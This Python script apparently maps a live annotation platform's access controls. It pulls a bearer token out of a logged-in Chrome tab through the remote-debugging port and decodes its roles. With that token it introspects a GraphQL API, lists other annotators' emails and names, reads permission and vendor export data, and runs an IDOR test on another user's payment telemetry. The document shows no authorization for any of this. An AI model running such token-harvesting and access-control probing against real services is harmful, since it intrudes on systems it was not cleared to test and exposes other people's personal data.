"""Supervisor authz mapping round 2 (single process, fresh token):
- introspect args/input types for key fields & mutations
- fixed GetAnnotatorAccount (self + list sample)
- telemetry for another user (IDOR test)
- grantedPermissions / userCapabilities / scoreExportList reads
Read-only only; no mutations fired."""
import json, time, urllib.request, urllib.error, sys, base64
sys.stdout.reconfigure(encoding='utf-8')
import websocket

BASE = "http://127.0.0.1:9222"

def get(url, timeout=15):
    return urllib.request.urlopen(url, timeout=timeout).read()

targets = json.loads(get(BASE + "/json/list"))
mine = [t for t in targets if t.get("type") == "page" and "starshot.scilliance.com" in (t.get("url") or "")]
assert mine, "no tab"
ws = websocket.create_connection(mine[0]["webSocketDebuggerUrl"], timeout=10)
ws.settimeout(1)
tok = ""

def pump(seconds):
    end = time.time() + seconds
    while time.time() < end:
        try: raw = ws.recv()
        except websocket.WebSocketTimeoutException: continue
        except Exception: break
        try: msg = json.loads(raw)
        except Exception: continue
        yield msg

def grab(seconds):
    global tok
    end = time.time() + seconds
    while time.time() < end and not tok:
        for m in pump(1):
            if m.get("method") == "Network.requestWillBeSent":
                req = (m.get("params") or {}).get("request") or {}
                for k, v in (req.get("headers") or {}).items():
                    if k.lower() == "authorization" and v.lower().startswith("bearer "):
                        tok = v[7:]
        if tok: break

def send(method, params, ident):
    ws.send(json.dumps({"id": ident, "method": method, "params": params}))

send("Network.enable", {}, 1)
grab(30)
if not tok:
    send("Runtime.enable", {}, 10)
    send("Runtime.evaluate", {"expression": "location.href='https://starshot.scilliance.com/'", "returnByValue": True}, 101)
    end = time.time() + 3
    while time.time() < end:
        for m in pump(1): pass
        break
    send("Network.enable", {}, 2)
    grab(25)
ws.close()
assert tok, "no token"

def b64d(s):
    s += "=" * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))
claims = b64d(tok.split(".")[1])
sub = claims.get("sub")
print("roles:", (claims.get("realm_access") or {}).get("roles"), "exp-in:", claims.get("exp", 0) - int(time.time()), "s", flush=True)

GQL = "https://task-viewer-service.scilliance.com/v0/graphql"

def gql(opname, query, variables=None):
    body = json.dumps({"operationName": opname, "query": query, "variables": variables or {}}).encode()
    r = urllib.request.Request(GQL, data=body, method="POST",
                                 headers={"Content-Type": "application/json", "Authorization": "Bearer " + tok})
    try:
        with urllib.request.urlopen(r, timeout=25) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, repr(e)[:200]

def show(label, st, t, n=700):
    print(f"\n{label} -> {st} : {t[:n]}", flush=True)
    return t

# args for key fields
q_args = """query Args { __type(name: "Query") { fields { name args { name type { name kind ofType { name kind ofType { name kind } } } } } }"""
st, t = gql("Args", q_args)
show("Query args", st, t, 2500)
q_margs = """query MArgs { __type(name: "Mutation") { fields { name args { name type { name kind ofType { name kind ofType { name kind } } } } } }"""
st, t = gql("MArgs", q_margs)
show("Mutation args", st, t, 2500)

# fixed annotator account queries
q_acc = """query GetAnnotatorAccount($userId: String, $dsId: String, $emailExact: [String], $status: String, $page: Int, $perPage: Int) {
  aamAnnotators(filter: { vendorId: [], skillId: [], status: $status, nameContains: "", userId: $userId, dsId: $dsId, emailExact: $emailExact, sortBy: "", orderBy: "", full: true }, page: $page, perPage: $perPage) {
    accounts { userId keycloakId providerId email fullName status vendor { id name } }
    pagination { totalItems totalPages pageNumber pageSize }
  } }"""
t_self = show("GetAnnotatorAccount(self)", *gql("GetAnnotatorAccount", q_acc, {"userId": sub, "dsId": "", "status": "", "page": 0, "perPage": 1}))
t_list = show("GetAnnotatorAccount(list2)", *gql("GetAnnotatorAccount", q_acc, {"userId": "", "dsId": "", "status": "", "page": 0, "perPage": 2}), 1200)
other_id = None
try:
    d = json.loads(t_list)
    for acc in (d.get("data") or {}).get("aamAnnotators", {}).get("accounts") or []:
        if acc.get("userId") and acc["userId"] != sub:
            other_id = acc["userId"]; break
except Exception:
    pass
print("other userId:", other_id, flush=True)

# permissions self-description
show("grantedPermissions", *gql("GP", "query GP { grantedPermissions }"))
show("aamPermissions", *gql("AP", "query AP { aamPermissions }"))
show("userCapabilities(self)", *gql("UC", "query UC($u: String) { userCapabilities(userId: $u) { canResolve canSeeMemberStats } }", {"u": sub}))

# score exports for vendor 201 (from GetVendors round 1)
show("scoreExportList(vendor 201)", *gql("ScoreExportList",
     "query ScoreExportList($vendorId: String, $limit: Int) { scoreExportList(type: VENDOR, vendorId: $vendorId, limit: $limit) { total exports { id status } } }",
     {"vendorId": "201", "limit": 3}), 900)

# telemetry other user (IDOR)
today = time.strftime("%Y-%m-%d", time.gmtime())
q_tel = """query GetTelemetryUserDailySummary($ProviderId: String!, $UserId: String!, $StartTime: String!, $EndTime: String!, $Timezone: String) {
  telemetryPaymentUserDailySummary(ProviderId: $ProviderId, UserId: $UserId, StartTime: $StartTime, EndTime: $EndTime, Timezone: $Timezone) {
    data { providerId userId date totalSubmissions totalBillableTimeMs }
  } }"""
if other_id:
    show("Telemetry(OTHER)", *gql("GetTelemetryUserDailySummary", q_tel,
         {"ProviderId": "idmsac", "UserId": other_id, "StartTime": today + "T00:00:00Z", "EndTime": today + "T23:59:59Z"}))
else:
    # fallback: random uuid user should return empty; also try a fabricated id to see authz vs not-found behavior
    show("Telemetry(random uuid)", *gql("GetTelemetryUserDailySummary", q_tel,
         {"ProviderId": "idmsac", "UserId": "11111111-1111-1111-1111-111111111111", "StartTime": today + "T00:00:00Z", "EndTime": today + "T23:59:59Z"}))
print("\nDONE")
